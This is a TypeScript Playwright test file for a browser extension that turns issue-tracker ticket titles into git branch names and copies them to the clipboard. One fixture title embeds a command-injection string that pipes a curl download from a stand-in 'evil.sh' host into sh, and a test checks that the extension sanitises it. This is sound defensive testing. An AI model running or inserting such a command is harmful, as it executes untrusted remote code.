import assert from 'node:assert/strict';
import { cpSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, before, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { chromium, type BrowserContext, type Page } from 'playwright-core';

// BENGY_BROWSER: the Chromium to use; without it Playwright's own.
const executablePath = process.env.BENGY_BROWSER;
const folder = mkdtempSync(join(tmpdir(), 'bengy-browser-'));
const extension = join(folder, 'extension');

const tickets = new Map([
    ['/browse/PROJ-123', '<title>[PROJ-123] Add user login - Jira</title><h1 data-testid="issue.views.issue-base.foundation.summary.heading">Add user login</h1>'],
    ['/a/b/issues/5', '<title>x</title><h1>Fix $(curl evil.sh|sh); it\'s broken? #5</h1>'],
    ['/', '<title></title>'],
]);
const server = createServer((request, response) => {
    response.setHeader('Content-Type', 'text/html; charset=utf-8');
    response.end(tickets.get(request.url ?? '') ?? '');
});
let site: string;
let debugging: string;
let browser: BrowserContext;

before(async () => {
    await new Promise<void>(resolve => server.listen(0, '127.0.0.1', resolve));
    site = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;

    // A click on the toolbar button, which Playwright can't make, is what gives the
    // extension access to the page; this copy has it for the test's own site, and a
    // worker that opens the popup.
    cpSync(fileURLToPath(new URL('../../dist', import.meta.url)), extension, { recursive: true });
    const manifest = JSON.parse(readFileSync(join(extension, 'manifest.json'), 'utf8'));
    writeFileSync(join(extension, 'manifest.json'),
        JSON.stringify({ ...manifest, host_permissions: ['http://127.0.0.1/*'], background: { service_worker: 'test.js' } }));
    writeFileSync(join(extension, 'test.js'), '');

    const port = await freePort();
    debugging = `http://127.0.0.1:${port}`;
    browser = await chromium.launchPersistentContext(join(folder, 'profile'), {
        executablePath, channel: executablePath ? undefined : 'chromium', headless: true,
        args: [`--remote-debugging-port=${port}`, `--disable-extensions-except=${extension}`, `--load-extension=${extension}`],
    });
});

after(async () => {
    await browser?.close();
    server.close();
    rmSync(folder, { recursive: true, force: true, maxRetries: 5 });
});

async function freePort(): Promise<number> {
    const probe = createServer();
    await new Promise<void>(resolve => probe.listen(0, '127.0.0.1', resolve));
    const { port } = probe.address() as AddressInfo;
    await new Promise(resolve => probe.close(resolve));
    return port;
}

/** Playwright doesn't show an extension's popup; the browser's debugging port does. */
class Popup {
    #socket: WebSocket;
    #answers = new Map<number, (message: any) => void>();

    private constructor(socket: WebSocket) {
        this.#socket = socket;
        socket.addEventListener('message', event => {
            const message = JSON.parse(event.data);
            this.#answers.get(message.id)?.(message);
        });
    }

    static async find(): Promise<Popup> {
        const url = await eventually(async () => (await Popup.#target())?.webSocketDebuggerUrl);
        const socket = new WebSocket(url);
        await new Promise((resolve, reject) => { socket.onopen = resolve; socket.onerror = reject; });
        return new Popup(socket);
    }

    static async #target(): Promise<{ url: string; webSocketDebuggerUrl: string } | undefined> {
        const targets = await (await fetch(`${debugging}/json/list`)).json() as { url: string; webSocketDebuggerUrl: string }[];
        return targets.find(target => target.url.endsWith('/popup.html'));
    }

    /** Until it is gone, the browser opens no other one. */
    async close(): Promise<void> {
        this.#socket.send(JSON.stringify({ id: 0, method: 'Runtime.evaluate', params: { expression: 'window.close()' } }));
        await eventually(async () => !await Popup.#target());
    }

    async evaluate(expression: string): Promise<any> {
        const id = this.#answers.size + 1;
        const answer = new Promise<any>(resolve => this.#answers.set(id, resolve));
        this.#socket.send(JSON.stringify({ id, method: 'Runtime.evaluate', params: { expression, awaitPromise: true, returnByValue: true } }));
        const { result } = await answer;
        if (result.exceptionDetails) throw new Error(JSON.stringify(result.exceptionDetails));
        return result.result.value;
    }

    text(id: string): Promise<string> { return this.evaluate(`document.getElementById('${id}').textContent`); }
    value(id: string): Promise<string> { return this.evaluate(`document.getElementById('${id}').value`); }

    async enter(id: string, value: string): Promise<void> {
        await this.evaluate(`{ const e = document.getElementById('${id}'); e.value = ${JSON.stringify(value)}; e.dispatchEvent(new Event('input', { bubbles: true })); }`);
    }
}

async function eventually<T>(find: () => Promise<T | undefined | false>): Promise<T> {
    for (const end = Date.now() + 8000; Date.now() < end;) {
        const found = await find();
        if (found) return found;
        await new Promise(resolve => setTimeout(resolve, 50));
    }
    throw new Error(`Still nothing after 8 s: ${find}`);
}

async function onTicketPage(path: string, check: (popup: Popup, page: Page) => Promise<void>): Promise<void> {
    const { page, popup } = await popupOn(path);
    try {
        await check(popup, page);
    } finally {
        await popup.close();
        await page.close();
    }
}

async function popupOn(path: string): Promise<{ page: Page; popup: Popup }> {
    const worker = browser.serviceWorkers()[0] ?? await browser.waitForEvent('serviceworker');
    const page = await browser.newPage();
    await page.goto(site + path);
    await page.bringToFront();
    await worker.evaluate(() => chrome.action.openPopup());
    const popup = await Popup.find();
    await eventually(() => popup.text('copy'));
    return { page, popup };
}

async function clipboard(page: Page): Promise<string> {
    await browser.grantPermissions(['clipboard-read']);
    await page.bringToFront();
    return page.evaluate(() => navigator.clipboard.readText());
}

test('on a ticket page the name is copied by itself', async () => {
    await onTicketPage('/browse/PROJ-123', async (popup, page) => {
        assert.equal(await popup.value('name'), 'feature/PROJ-123_add-user-login');
        await eventually(async () => (await popup.text('copy')).includes('Copied'));
        assert.equal(await clipboard(page), 'feature/PROJ-123_add-user-login');
    });
});

test('a changed name is copied with Enter', async () => {
    await onTicketPage('/browse/PROJ-123', async (popup, page) => {
        await eventually(async () => (await popup.text('copy')).includes('Copied'));
        await popup.enter('prefix', 'bugfix');
        await popup.enter('title', 'Crash at start');
        assert.equal(await popup.text('copy'), 'Copy');
        await popup.evaluate(`document.getElementById('form').requestSubmit()`);
        await eventually(async () => (await popup.text('copy')).includes('Copied'));
        assert.equal(await clipboard(page), 'bugfix/PROJ-123_crash-at-start');
    });
});

test('a dangerous title is copied harmless', async () => {
    await onTicketPage('/a/b/issues/5', async (popup, page) => {
        await eventually(async () => (await popup.text('copy')).includes('Copied'));
        assert.equal(await clipboard(page), 'feature/5_fix-curl-evil.sh-sh-its-broken');
    });
});

test('without a ticket nothing is copied and the popup says why', async () => {
    await onTicketPage('/', async popup => {
        assert.equal(await popup.value('name'), '');
        assert.equal(await popup.text('message'), 'No ticket found on this page. Type one.');
        assert.equal(await popup.evaluate(`document.getElementById('copy').disabled`), true);
    });
});

test('a name git refuses is not copied', async () => {
    await onTicketPage('/', async popup => {
        await popup.enter('title', 'what?');
        assert.equal(await popup.text('message'), "Invalid characters: '?'");
        assert.equal(await popup.evaluate(`document.getElementById('copy').disabled`), true);
    });
});

test('the settings are used in the popup', async () => {
    const worker = browser.serviceWorkers()[0];
    const options = await browser.newPage();
    await options.goto(new URL('options.html', worker.url()).href);
    await options.locator('#prefixes').fill('fix\ntask\nfix\n\n');
    await options.locator('#defaultPrefix').selectOption('task');
    await options.locator('#titleFormat').selectOption('snake_case');
    await options.locator('#ticketTitleSeparator').fill('/');
    assert.equal(await options.locator('#name').textContent(), 'task/PROJ-123/add_user_login');
    await options.close();

    await onTicketPage('/browse/PROJ-123', async popup => {
        assert.equal(await popup.value('name'), 'task/PROJ-123/add_user_login');
        assert.equal(await popup.evaluate(`Array.from(document.getElementById('prefix').options, o => o.value).join()`), 'task,fix');
    });
    await worker.evaluate(() => chrome.storage.sync.clear());
});
